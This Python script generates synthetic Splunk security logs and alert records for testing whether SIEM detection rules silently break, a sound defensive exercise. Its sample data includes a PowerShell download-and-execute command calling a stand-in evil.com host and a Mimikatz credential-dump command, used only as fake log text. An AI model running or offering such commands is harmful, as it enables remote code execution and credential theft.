"""
Synthetic data generator for The Canary in the SIEM.

Generates 90 days of:
1. Raw security events across multiple source types
2. Alert trigger records in a summary index (simulating detection rule firings)

Three rules are deliberately "broken" after day 76-82 to demonstrate detection.
"""

import argparse
import json
import random
import sys
import time
from datetime import datetime, timedelta

# Detection rules and their expected behavior
RULES = [
    {
        "name": "detect_brute_force_ssh",
        "sourcetype": "linux_secure",
        "index": "security",
        "avg_alerts_per_day": 0.7,  # ~5/week
        "break_day": 76,
        "break_type": "source_dies",
    },
    {
        "name": "detect_lateral_movement_smb",
        "sourcetype": "WinEventLog:Security",
        "index": "security",
        "avg_alerts_per_day": 0.43,  # ~3/week
        "break_day": 80,
        "break_type": "field_rename",
    },
    {
        "name": "detect_dns_exfiltration",
        "sourcetype": "stream:dns",
        "index": "network",
        "avg_alerts_per_day": 0.29,  # ~2/week
        "break_day": 82,
        "break_type": "volume_drop",
    },
    {
        "name": "detect_privilege_escalation",
        "sourcetype": "linux_secure",
        "index": "security",
        "avg_alerts_per_day": 0.57,  # ~4/week
        "break_day": None,
        "break_type": None,
    },
    {
        "name": "detect_malware_callback",
        "sourcetype": "proxy_logs",
        "index": "network",
        "avg_alerts_per_day": 0.86,  # ~6/week
        "break_day": None,
        "break_type": None,
    },
    {
        "name": "detect_data_exfil_large_upload",
        "sourcetype": "proxy_logs",
        "index": "network",
        "avg_alerts_per_day": 0.14,  # ~1/week
        "break_day": None,
        "break_type": None,
    },
    {
        "name": "detect_suspicious_powershell",
        "sourcetype": "WinEventLog:PowerShell",
        "index": "security",
        "avg_alerts_per_day": 1.14,  # ~8/week
        "break_day": None,
        "break_type": None,
    },
    {
        "name": "detect_unauthorized_access",
        "sourcetype": "linux_secure",
        "index": "security",
        "avg_alerts_per_day": 0.29,  # ~2/week
        "break_day": None,
        "break_type": None,
    },
]

# Hosts that generate events
HOSTS = {
    "linux_secure": ["web-prod-01", "web-prod-02", "db-prod-01", "app-prod-01"],
    "WinEventLog:Security": ["dc-01.corp.local", "dc-02.corp.local", "ws-finance-01"],
    "WinEventLog:PowerShell": ["ws-finance-01", "ws-dev-03", "srv-build-01"],
    "stream:dns": ["dns-resolver-01", "dns-resolver-02"],
    "proxy_logs": ["proxy-edge-01", "proxy-edge-02"],
}

# Sample event templates
EVENT_TEMPLATES = {
    "linux_secure": [
        'Failed password for {user} from {ip} port {port} ssh2',
        'Accepted publickey for {user} from {ip} port {port} ssh2',
        'pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost={ip} user={user}',
        'sudo: {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}',
    ],
    "WinEventLog:Security": [
        'An account was successfully logged on. Subject: Security ID: S-1-5-18 Logon Type: 3 New Logon: Security ID: S-1-5-21-{sid} Account Name: {user} Workstation Name: {host}',
        'A logon was attempted using explicit credentials. Subject: Account Name: {user} Target Server: {host} Additional Information: {ip}',
        'Special privileges assigned to new logon. Subject: Security ID: S-1-5-21-{sid} Account Name: {user}',
    ],
    "WinEventLog:PowerShell": [
        'Creating Scriptblock text: {cmd}',
        'CommandInvocation(Invoke-Expression): "{cmd}"',
    ],
    "stream:dns": [
        '{{"query":"{domain}","query_type":"A","src_ip":"{ip}","dest_ip":"8.8.8.8","bytes_out":{bytes}}}',
    ],
    "proxy_logs": [
        '{ip} - {user} [{timestamp}] "GET http://{domain}/{path} HTTP/1.1" {status} {bytes}',
        '{ip} - {user} [{timestamp}] "POST http://{domain}/{path} HTTP/1.1" {status} {bytes}',
    ],
}

USERS = ["jsmith", "admin", "svc_backup", "jdoe", "mwilson", "klee", "root"]
IPS = ["10.0.1." + str(i) for i in range(10, 50)] + ["192.168.1." + str(i) for i in range(100, 200)]
DOMAINS_NORMAL = ["google.com", "microsoft.com", "github.com", "slack.com", "aws.amazon.com"]
DOMAINS_SUSPICIOUS = ["c2-{n}.evil.xyz", "data-{n}.exfil.cc", "update-{n}.malware.tk"]
COMMANDS_NORMAL = ["/bin/ls", "/usr/bin/apt update", "/bin/cat /var/log/syslog"]
COMMANDS_SUSPICIOUS = [
    "IEX(New-Object Net.WebClient).DownloadString('http://evil.com/shell.ps1')",
    "Invoke-Mimikatz -DumpCreds",
    "-enc JABjAGwAaQBlAG4AdAA=",
]


def generate_event(sourcetype, timestamp, suspicious=False):
    """Generate a single raw event for the given sourcetype."""
    templates = EVENT_TEMPLATES[sourcetype]
    template = random.choice(templates)
    host = random.choice(HOSTS[sourcetype])

    domain = random.choice(DOMAINS_SUSPICIOUS).format(n=random.randint(1, 99)) if suspicious else random.choice(DOMAINS_NORMAL)
    cmd = random.choice(COMMANDS_SUSPICIOUS) if suspicious else random.choice(COMMANDS_NORMAL)

    event_text = template.format(
        user=random.choice(USERS),
        ip=random.choice(IPS),
        port=random.randint(1024, 65535),
        host=host,
        domain=domain,
        cmd=cmd,
        sid=f"{random.randint(1000,9999)}-{random.randint(1000,9999)}",
        bytes=random.randint(50, 500000) if suspicious else random.randint(50, 5000),
        status=random.choice([200, 301, 403, 500]),
        path=f"{'upload' if suspicious else 'api'}/{'exfil' if suspicious else 'data'}/{random.randint(1,100)}",
        timestamp=timestamp.strftime("%d/%b/%Y:%H:%M:%S +0000"),
        n=random.randint(1, 99),
    )

    return {
        "_time": timestamp.isoformat(),
        "host": host,
        "sourcetype": sourcetype,
        "event": event_text,
    }


def generate_alert_record(rule, timestamp, count):
    """Generate a summary index record for an alert firing."""
    return {
        "_time": timestamp.isoformat(),
        "sourcetype": "canary:alert_tracker",
        "rule_name": rule["name"],
        "trigger_count": count,
        "source_index": rule["index"],
        "source_sourcetype": rule["sourcetype"],
    }


def should_rule_fire(rule, day_num):
    """Determine if a rule should fire on a given day, accounting for breaks."""
    if rule["break_day"] and day_num >= rule["break_day"]:
        return 0
    # Poisson-distributed firing with weekly seasonality
    weekday = day_num % 7
    weekday_factor = 1.3 if weekday < 5 else 0.5
    rate = rule["avg_alerts_per_day"] * weekday_factor
    # Use poisson for count data (handles low rates better than gaussian)
    count = 0
    # Manual poisson sampling
    L = 2.718281828 ** (-rate)
    k = 0
    p = 1.0
    while True:
        k += 1
        p *= random.random()
        if p < L:
            break
    count = k - 1
    return count


def should_generate_raw_events(rule, day_num):
    """For broken rules, determine if raw events should still flow (with modifications)."""
    if not rule["break_day"] or day_num < rule["break_day"]:
        return True, False  # normal flow, not broken
    if rule["break_type"] == "source_dies":
        return False, False  # no events at all
    if rule["break_type"] == "field_rename":
        return True, True  # events flow but fields are wrong
    if rule["break_type"] == "volume_drop":
        return random.random() < 0.05, False  # 95% drop
    return True, False


def generate_all_data(days=90, seed=42):
    """Generate the complete synthetic dataset."""
    random.seed(seed)
    now = datetime.now().replace(hour=0, minute=0, second=0, microsecond=0)
    start = now - timedelta(days=days)

    raw_events = []
    alert_records = []

    for day_num in range(days):
        day_start = start + timedelta(days=day_num)

        # Generate raw events for each sourcetype
        sourcetypes_today = set()
        for rule in RULES:
            st = rule["sourcetype"]
            if st in sourcetypes_today:
                continue
            sourcetypes_today.add(st)

            should_gen, is_broken = should_generate_raw_events(rule, day_num)
            if not should_gen:
                continue

            # Generate 50-200 raw events per sourcetype per day
            n_events = random.randint(50, 200)
            for _ in range(n_events):
                ts = day_start + timedelta(
                    hours=random.randint(0, 23),
                    minutes=random.randint(0, 59),
                    seconds=random.randint(0, 59),
                )
                suspicious = random.random() < 0.1
                event = generate_event(st, ts, suspicious)
                if is_broken and st == "WinEventLog:Security":
                    # Simulate field rename: TargetUserName -> TargetUser
                    event["event"] = event["event"].replace("Account Name:", "AccountName:")
                raw_events.append(event)

        # Generate alert trigger records
        for rule in RULES:
            count = should_rule_fire(rule, day_num)
            if count > 0:
                ts = day_start + timedelta(hours=random.randint(6, 22))
                alert_records.append(generate_alert_record(rule, ts, count))

    return raw_events, alert_records


def write_splunk_hec_format(events, output_file):
    """Write events in Splunk HEC JSON format (one JSON per line)."""
    with open(output_file, "w") as f:
        for event in events:
            hec_event = {
                "time": int(datetime.fromisoformat(event["_time"]).timestamp()),
                "host": event.get("host", "generator"),
                "sourcetype": event["sourcetype"],
                "event": event.get("event", json.dumps({k: v for k, v in event.items() if k not in ("_time", "host", "sourcetype", "event")})),
            }
            if "index" in event:
                hec_event["index"] = event["index"]
            f.write(json.dumps(hec_event) + "\n")


def write_summary_csv(alert_records, output_file):
    """Write alert records as CSV for easy Splunk ingestion."""
    with open(output_file, "w") as f:
        f.write("_time,rule_name,trigger_count,source_index,source_sourcetype\n")
        for rec in alert_records:
            f.write(f"{rec['_time']},{rec['rule_name']},{rec['trigger_count']},{rec['source_index']},{rec['source_sourcetype']}\n")


def print_stats(raw_events, alert_records):
    """Print generation statistics."""
    from collections import Counter
    st_counts = Counter(e["sourcetype"] for e in raw_events)
    rule_counts = Counter(r["rule_name"] for r in alert_records)
    total_triggers = {}
    for r in alert_records:
        total_triggers[r["rule_name"]] = total_triggers.get(r["rule_name"], 0) + r["trigger_count"]

    print(f"\n{'='*60}")
    print(f"SYNTHETIC DATA GENERATION COMPLETE")
    print(f"{'='*60}")
    print(f"\nRaw events: {len(raw_events)}")
    print(f"\nBy sourcetype:")
    for st, count in sorted(st_counts.items()):
        print(f"  {st}: {count}")
    print(f"\nAlert records: {len(alert_records)}")
    print(f"\nTotal triggers per rule:")
    for rule, count in sorted(total_triggers.items()):
        broken = any(r["name"] == rule and r["break_day"] for r in RULES)
        status = " [BROKEN]" if broken else ""
        print(f"  {rule}: {count}{status}")


def main():
    parser = argparse.ArgumentParser(description="Generate synthetic data for Canary in the SIEM")
    parser.add_argument("--days", type=int, default=90, help="Number of days of history to generate")
    parser.add_argument("--seed", type=int, default=42, help="Random seed for reproducibility")
    parser.add_argument("--output-dir", type=str, default="./output", help="Output directory")
    parser.add_argument("--format", choices=["hec", "csv", "both"], default="both", help="Output format")
    args = parser.parse_args()

    import os
    os.makedirs(args.output_dir, exist_ok=True)

    print(f"Generating {args.days} days of synthetic security data (seed={args.seed})...")
    raw_events, alert_records = generate_all_data(days=args.days, seed=args.seed)

    if args.format in ("hec", "both"):
        raw_file = os.path.join(args.output_dir, "raw_events.json")
        write_splunk_hec_format(raw_events, raw_file)
        print(f"Wrote raw events to {raw_file}")

    if args.format in ("csv", "both"):
        summary_file = os.path.join(args.output_dir, "alert_summary.csv")
        write_summary_csv(alert_records, summary_file)
        print(f"Wrote alert summary to {summary_file}")

    # Also write alert records as HEC for direct ingestion
    if args.format in ("hec", "both"):
        alert_hec_file = os.path.join(args.output_dir, "alert_events.json")
        alert_hec = []
        for rec in alert_records:
            alert_hec.append({
                "_time": rec["_time"],
                "host": "canary-agent",
                "sourcetype": "canary:alert_tracker",
                "event": json.dumps({k: v for k, v in rec.items() if k != "_time"}),
            })
        write_splunk_hec_format(alert_hec, alert_hec_file)
        print(f"Wrote alert HEC events to {alert_hec_file}")

    print_stats(raw_events, alert_records)


if __name__ == "__main__":
    main()
